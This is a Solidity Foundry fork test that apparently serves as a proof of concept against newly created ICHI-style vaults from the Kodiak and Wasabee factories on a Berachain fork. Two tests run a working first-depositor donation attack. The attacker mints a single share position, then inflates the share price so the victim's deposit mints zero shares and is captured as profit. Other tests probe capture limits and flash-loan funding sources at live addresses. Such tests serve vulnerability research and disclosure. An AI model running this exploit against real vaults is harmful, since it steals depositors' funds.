// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IVault is IERC20 {
    function totalSupply() external view returns (uint256);
    function deposit(uint256, uint256, address) external returns (uint256);
    function withdraw(uint256, address) external returns (uint256, uint256);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function allowToken0() external view returns (bool);
    function allowToken1() external view returns (bool);
    function getTotalAmounts() external view returns (uint256, uint256);
}
interface IKodiakFactory {
    function createICHIVault(address, bool, address, bool, uint24) external returns (address);
}
interface IWasabeeFactory {
    function createICHIVault(address, bool, address, bool) external returns (address);
}
interface IMorphoFlash {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}
contract Ex110ForkTest is Test {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant HENLO = 0xb2F776e9c1C926C4b2e54182Fac058dA9Af0B6A5;
    address constant WETH  = 0x2F6F07CDcf3588944Bf4C42aC74ff24bF56e7590;
    address constant KODIAK = 0x8cCd02E769e6A668a447Bd15e134C31bEccd8182;
    address constant WASABEE = 0x7d125D0766C968353454b7A67bB2D61a97E5665d;
    address constant BEND_MORPHO = 0x24147243f9c08d835C218Cda1e135f8dFD0517D0;
    address constant BEX_VAULT = 0x4Be03f781C497A489E3cB0287833452cA9B9E80B;
    address constant HONEYPOT_EMPTY = 0x6fD17545d7787FDF7E8Ce6911D2D206a46d764A4;
    address constant KODIAK_LOWSUP = 0xa4eF88d79072CBb070Be4Ad9D90A5dEd4D8FA8e0;
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM = address(0xB0B);

    function onMorphoFlashLoan(uint256 assets, bytes calldata data) external {
        address token = abi.decode(data, (address));
        IERC20(token).approve(msg.sender, assets);
    }

    function setUp() public {
        string memory url = vm.envString("FORK_URL");
        uint256 blk = vm.envUint("FORK_BLOCK");
        vm.createSelectFork(url, blk);
    }

    function test_kodiak_fresh_vault_donation_at_fresh_pin() public {
        vm.prank(ATTACKER);
        address v = IKodiakFactory(KODIAK).createICHIVault(WBERA, false, HENLO, true, 10000);
        IVault nv = IVault(v);
        assertEq(nv.totalSupply(), 0);
        assertEq(nv.token1(), HENLO);
        assertTrue(nv.allowToken1());
        deal(HENLO, ATTACKER, 2_000e27);
        deal(HENLO, VICTIM, 1_000e24);
        uint256 V = 1_000e24; // 1e27 wei = 1e9 HENLO
        uint256 D = 1001 * V;
        uint256 a0 = IERC20(HENLO).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(HENLO).approve(v, type(uint256).max);
        uint256 shares = nv.deposit(0, 1, ATTACKER);
        assertEq(shares, 1000);
        IERC20(HENLO).transfer(v, D);
        vm.stopPrank();
        vm.prank(VICTIM);
        IERC20(HENLO).approve(v, type(uint256).max);
        vm.prank(VICTIM);
        uint256 vs = nv.deposit(0, V, VICTIM);
        assertEq(vs, 0);
        assertEq(nv.balanceOf(VICTIM), 0);
        vm.prank(ATTACKER);
        (uint256 o0, uint256 o1) = nv.withdraw(shares, ATTACKER);
        assertEq(o0, 0);
        assertEq(o1, D + V + 1);
        int256 pnl = int256(IERC20(HENLO).balanceOf(ATTACKER)) - int256(a0);
        assertEq(uint256(pnl), V);
        emit log_named_uint("kodiak_victim_shares", vs);
        emit log_named_uint("kodiak_attacker_pnl_wei", uint256(pnl));
    }

    function test_wasabee_fresh_vault_donation_at_fresh_pin() public {
        vm.prank(ATTACKER);
        address v = IWasabeeFactory(WASABEE).createICHIVault(WETH, false, WBERA, true);
        IVault nv = IVault(v);
        assertEq(nv.totalSupply(), 0);
        assertEq(nv.token1(), WBERA);
        uint256 V = 100_000e18;
        uint256 D = 1001 * V;
        deal(WBERA, ATTACKER, 200_000_000e18);
        deal(WBERA, VICTIM, 100_000e18);
        uint256 a0 = IERC20(WBERA).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(WBERA).approve(v, type(uint256).max);
        uint256 shares = nv.deposit(0, 1, ATTACKER);
        assertEq(shares, 1000);
        IERC20(WBERA).transfer(v, D);
        vm.stopPrank();
        vm.prank(VICTIM);
        IERC20(WBERA).approve(v, type(uint256).max);
        vm.prank(VICTIM);
        uint256 vs = nv.deposit(0, V, VICTIM);
        assertEq(vs, 0);
        vm.prank(ATTACKER);
        (, uint256 o1) = nv.withdraw(shares, ATTACKER);
        assertEq(o1, D + V + 1);
        int256 pnl = int256(IERC20(WBERA).balanceOf(ATTACKER)) - int256(a0);
        assertEq(uint256(pnl), V);
        emit log_named_uint("wasabee_victim_shares", vs);
        emit log_named_uint("wasabee_attacker_pnl_wei", uint256(pnl));
    }

    function test_no_victim_donation_recovered_no_profit() public {
        vm.prank(ATTACKER);
        address v = IKodiakFactory(KODIAK).createICHIVault(WBERA, false, HENLO, true, 10000);
        IVault nv = IVault(v);
        uint256 D = 1001e15;
        deal(HENLO, ATTACKER, D + 10);
        uint256 a0 = IERC20(HENLO).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(HENLO).approve(v, type(uint256).max);
        uint256 shares = nv.deposit(0, 1, ATTACKER);
        IERC20(HENLO).transfer(v, D);
        (uint256 o0, uint256 o1) = nv.withdraw(shares, ATTACKER);
        vm.stopPrank();
        int256 pnl = int256(IERC20(HENLO).balanceOf(ATTACKER)) - int256(a0);
        assertEq(o0, 0);
        assertEq(o1, D + 1);
        assertEq(pnl, 0);
        emit log_named_uint("no_victim_recovered", o1);
    }

    function test_empty_honeypot_leftover_fees_not_capturable() public {
        IVault v = IVault(HONEYPOT_EMPTY);
        assertEq(v.totalSupply(), 0);
        (uint256 t0Before, uint256 t1Before) = v.getTotalAmounts();
        deal(WBERA, ATTACKER, 1e16);
        uint256 a0 = IERC20(WBERA).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(WBERA).approve(HONEYPOT_EMPTY, type(uint256).max);
        uint256 shares = v.deposit(1e15, 0, ATTACKER);
        (uint256 o0,) = v.withdraw(shares, ATTACKER);
        vm.stopPrank();
        uint256 a1 = IERC20(WBERA).balanceOf(ATTACKER);
        assertEq(o0, 1e15);
        assertEq(a1, a0);
        (uint256 t0After, uint256 t1After) = v.getTotalAmounts();
        emit log_named_uint("honeypot_t0_before", t0Before);
        emit log_named_uint("honeypot_t0_after", t0After);
        emit log_named_uint("honeypot_t1_before", t1Before);
        emit log_named_uint("honeypot_t1_after", t1After);
        assertEq(t0After, t0Before);
    }

    function test_lowsupply_kodiak_cannot_capture_existing_assets() public {
        IVault v = IVault(KODIAK_LOWSUP);
        uint256 tsBefore = v.totalSupply();
        assertGt(tsBefore, 1e16);
        address t0 = v.token0();
        deal(t0, ATTACKER, 1e18);
        uint256 a0 = IERC20(t0).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(t0).approve(KODIAK_LOWSUP, type(uint256).max);
        uint256 shares = v.deposit(1e17, 0, ATTACKER);
        (uint256 o0,) = v.withdraw(shares, ATTACKER);
        vm.stopPrank();
        uint256 a1 = IERC20(t0).balanceOf(ATTACKER);
        emit log_named_uint("lowsupply_shares", shares);
        emit log_named_uint("lowsupply_deposit", 1e17);
        emit log_named_uint("lowsupply_withdraw0", o0);
        assertLe(a1, a0);
    }

    function test_bend_morpho_flashloan_100_wbera_zero_fee() public {
        uint256 before = IERC20(WBERA).balanceOf(address(this));
        IMorphoFlash(BEND_MORPHO).flashLoan(WBERA, 100e18, abi.encode(WBERA));
        assertEq(IERC20(WBERA).balanceOf(address(this)), before);
        emit log_named_uint("morpho_flash_100wbera_repaid", 100e18);
        // Requesting more than Morpho's live WBERA balance must revert.
        bool ok;
        try IMorphoFlash(BEND_MORPHO).flashLoan(WBERA, 1_000e18, abi.encode(WBERA)) { ok = true; } catch { ok = false; }
        assertFalse(ok);
        emit log_named_uint("morpho_flash_1000wbera_possible", ok ? 1 : 0);
    }

    function test_bex_vault_flash_fee_is_100pct() public {
        (bool ok, bytes memory ret) = BEX_VAULT.staticcall(abi.encodeWithSignature("getProtocolFeesCollector()"));
        // BEX vault exposes no direct fee getter; ProtocolFeesCollector at 0xB8Cf...
        // Query its getFlashLoanFeePercentage() via staticcall to the collector.
        address pfc = 0xB8Cf46Cf1b1476E707619913a70B2085d26f1707;
        (bool ok2, bytes memory ret2) = pfc.staticcall(abi.encodeWithSignature("getFlashLoanFeePercentage()"));
        assertTrue(ok2);
        uint256 feePct = abi.decode(ret2, (uint256));
        emit log_named_uint("bex_flashloan_fee_pct_1e18", feePct);
        assertEq(feePct, 1e18);
        // live BEX WBERA balance check
        uint256 bal = IERC20(WBERA).balanceOf(BEX_VAULT);
        emit log_named_uint("bex_vault_wbera_balance", bal);
        assertGt(bal, 0);
        // silence unused
        ok;
        ret;
    }
}
